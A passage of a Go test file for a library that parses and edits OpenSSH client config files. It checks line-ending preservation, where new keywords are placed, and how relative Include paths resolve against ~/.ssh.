	if got := b.Get("User"); got != "win" {
		t.Errorf("User = %q, want win", got)
	}
	params := MergeParams(b.Params(), map[string]string{"HostName": "new.example.com", "Port": "2222"}, []string{"HostName", "Port"})
	if err := b.Update(b.Patterns, params); err != nil {
		t.Fatalf("update: %v", err)
	}
	if _, err := set.AddHost(f, []string{"third"}, []Param{{Key: "HostName", Value: "third.example.com"}}); err != nil {
		t.Fatalf("add: %v", err)
	}
	want := "# written on Windows\r\n" +
		"Host crlf\r\n" +
		"  HostName new.example.com\r\n" +
		"\t# keep this\r\n" +
		"  User=win # tab-free\r\n" +
		"  Port 2222\r\n" +
		"\r\n" +
		"Host second\r\n" +
		"  HostName second.example.com\r\n" +
		"\r\n" +
		"Host third\r\n" +
		"  HostName third.example.com\r\n"
	if got := string(f.Bytes()); got != want {
		t.Errorf("got:\n%q\nwant:\n%q", got, want)
	}
}

// TestUnusualLineShapesAreEditable pins the other ways a file used to turn
// read-only: one CRLF line in an LF file, and a whitespace-only last line with
// no newline, which ssh_config gave no node at all.
func TestUnusualLineShapesAreEditable(t *testing.T) {
	for _, in := range []string{
		"Host a\n  User u\r\n",
		"Host a\n  User u\n   ",
		"Host a\n  User u\n\r\n",
		"Host a\r\n  User u",
	} {
		path := filepath.Join(t.TempDir(), "config")
		if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
			t.Fatal(err)
		}
		set, err := Load(path)
		if err != nil {
			t.Fatal(err)
		}
		if !set.Files[0].Editable() {
			t.Errorf("%q should be editable", in)
			continue
		}
		if got := string(set.Files[0].Bytes()); got != in {
			t.Errorf("round trip %q: got %q", in, got)
		}
		b := findHost(t, set, "a")
		if err := b.Update(b.Patterns, append(b.Params(), Param{Key: "Port", Value: "22"})); err != nil {
			t.Errorf("%q: update: %v", in, err)
		}
	}
}

// TestNewKeywordsGoAfterTheLastKeyword pins where a keyword the block did not
// have is written. Appending at the very end of the block put it after the
// blank line and any comment introducing the next Host, where it reads as
// belonging to the wrong block.
func TestNewKeywordsGoAfterTheLastKeyword(t *testing.T) {
	cases := []struct{ name, in, alias, want string }{
		{
			"before the blank line and the next host's comment",
			"Host a\n  HostName a.example.com\n\n# b is the database\nHost b\n  User b\n",
			"a",
			"Host a\n  HostName a.example.com\n  User me\n\n# b is the database\nHost b\n  User b\n",
		},
		{
			"after an Include, ahead of a trailing comment",
			"Host a\n  HostName a.example.com\n  Include extra.conf\n  # end of a\n",
			"a",
			"Host a\n  HostName a.example.com\n  Include extra.conf\n  User me\n  # end of a\n",
		},
		{
			"straight after the header when the block has no keywords",
			"Host a\n# b is the database\nHost b\n  User b\n",
			"a",
			"Host a\n  User me\n# b is the database\nHost b\n  User b\n",
		},
		{
			"where a removed keyword was",
			"Host a\n  HostName a.example.com\n  Port 22\n\nHost b\n",
			"a",
			"Host a\n  HostName a.example.com\n  User me\n\nHost b\n",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config")
			if err := os.WriteFile(path, []byte(tc.in), 0o600); err != nil {
				t.Fatal(err)
			}
			set, err := Load(path)
			if err != nil {
				t.Fatal(err)
			}
			b := findHost(t, set, tc.alias)
			var params []Param
			for _, p := range b.Params() {
				if p.Key != "Port" {
					params = append(params, p)
				}
			}
			if err := b.Update(b.Patterns, append(params, Param{Key: "User", Value: "me"})); err != nil {
				t.Fatal(err)
			}
			if got := string(set.Files[0].Bytes()); got != tc.want {
				t.Errorf("got  %q\nwant %q", got, tc.want)
			}
		})
	}
}

// TestPreambleKeywordGoesAfterItsComments covers the block with no header: a
// new default goes after the preamble's last non-blank line, ahead of the
// blank lines before the first Host, and flush left unless the preamble's own
// keywords are indented. When that line is an unterminated
// comment at the end of the file, it must be terminated first, or the keyword
// silently becomes part of the comment.
func TestPreambleKeywordGoesAfterItsComments(t *testing.T) {
	cases := []struct{ in, want string }{
		{"# defaults\n\nHost a\n  User a\n", "# defaults\nUser me\n\nHost a\n  User a\n"},
		{"# only a comment", "# only a comment\nUser me\n"},
		// Existing flush-left defaults: "" is their indent, not "unknown".
		{"Port 22\n\nHost a\n  User a\n", "Port 22\nUser me\n\nHost a\n  User a\n"},
		// Indented defaults keep their own style.
		{"\tPort 22\nHost a\n  User a\n", "\tPort 22\n\tUser me\nHost a\n  User a\n"},
		// No defaults yet: a blank line keeps them from reading as part of
		// the first host.
		{"Host a\n  User a\n", "User me\n\nHost a\n  User a\n"},
		{"Host a\r\n  User a", "User me\r\n\r\nHost a\r\n  User a"},
		{"", "User me\n"},
		{"\nHost a\n", "User me\n\nHost a\n"},
		{"# my config\nHost a\n", "# my config\nUser me\n\nHost a\n"},
		// Defaults already written against the first Host: that is the
		// file's style, and a new one joins them.
		{"Port 22\nHost a\n", "Port 22\nUser me\nHost a\n"},
	}
	for _, tc := range cases {
		path := filepath.Join(t.TempDir(), "config")
		if err := os.WriteFile(path, []byte(tc.in), 0o600); err != nil {
			t.Fatal(err)
		}
		set, err := Load(path)
		if err != nil {
			t.Fatal(err)
		}
		var global *Block
		for _, b := range set.Blocks() {
			if b.Kind == KindGlobal {
				global = b
			}
		}
		if global == nil {
			t.Fatalf("%q: no preamble block", tc.in)
		}
		if err := global.Update(nil, append(global.Params(), Param{Key: "User", Value: "me"})); err != nil {
			t.Fatal(err)
		}
		if got := string(set.Files[0].Bytes()); got != tc.want {
			t.Errorf("got  %q\nwant %q", got, tc.want)
		}
		// The file is still a sound basis for further edits, and loading
		// what was written gives the same blocks.
		if !set.Files[0].Editable() {
			t.Errorf("%q: not editable after adding a default", tc.in)
		}
		if err := global.Update(nil, append(global.Params(), Param{Key: "Port", Value: "2200"})); err != nil {
			t.Fatalf("%q: second edit: %v", tc.in, err)
		}
		if err := set.Save(); err != nil {
			t.Fatal(err)
		}
		again, err := Load(path)
		if err != nil {
			t.Fatal(err)
		}
		if !again.Files[0].Editable() || len(again.Hosts()) != len(set.Hosts()) {
			t.Errorf("%q: reloaded file is editable %v with %d hosts, want %d",
				tc.in, again.Files[0].Editable(), len(again.Hosts()), len(set.Hosts()))
		}
	}
}

// fakeSSHDir points $HOME at a temporary directory for the duration of the
// test and returns its .ssh directory, created 0700. Relative Include paths
// resolve against ~/.ssh, so tests that use them must control it.
func fakeSSHDir(t *testing.T) string {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	dir := filepath.Join(home, ".ssh")
	if err := os.Mkdir(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	return dir
}

// homeWithRootConf lays out testdata/root.conf and testdata/conf.d as a real
// ~/.ssh under a fake $HOME, and returns the path of the config.
func homeWithRootConf(t *testing.T) string {
	t.Helper()
	dir := fakeSSHDir(t)
	copyFile := func(from, to string) {
		data, err := os.ReadFile(from)
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(to, data, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	copyFile(filepath.Join("testdata", "root.conf"), filepath.Join(dir, "config"))
	if err := os.Mkdir(filepath.Join(dir, "conf.d"), 0o700); err != nil {
		t.Fatal(err)
	}
	entries, err := os.ReadDir(filepath.Join("testdata", "conf.d"))
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		copyFile(filepath.Join("testdata", "conf.d", e.Name()), filepath.Join(dir, "conf.d", e.Name()))
	}
	return filepath.Join(dir, "config")
}

// TestRelativeIncludeResolvesAgainstUserSSHDir pins OpenSSH's rule for a
// config outside ~/.ssh, as given with -config (Capsula passes it to ssh as
// -F). A relative Include is looked up in ~/.ssh, never next to the config:
// ssh -G on OpenSSH 10.0 ignores a file beside it. Resolving beside it showed
// and edited hosts that ssh never reads.
func TestRelativeIncludeResolvesAgainstUserSSHDir(t *testing.T) {
	sshDir := fakeSSHDir(t)
	elsewhere := t.TempDir()
	for _, f := range []struct{ dir, body string }{
		{sshDir, "Host from-ssh-dir\n"},
		{elsewhere, "Host beside-config\n"},
	} {
		if err := os.WriteFile(filepath.Join(f.dir, "extra.conf"), []byte(f.body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(sshDir, "tilde.conf"), []byte("Host via-tilde\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(elsewhere, "config")
	in := "Include extra.conf\nInclude ~/.ssh/tilde.conf\nHost main\n"
	if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	var aliases []string
	for _, b := range set.Hosts() {
		aliases = append(aliases, b.Alias())
	}
	if got := strings.Join(aliases, ","); got != "main,from-ssh-dir,via-tilde" {
		t.Errorf("hosts = %s, want main,from-ssh-dir,via-tilde", got)
	}
}
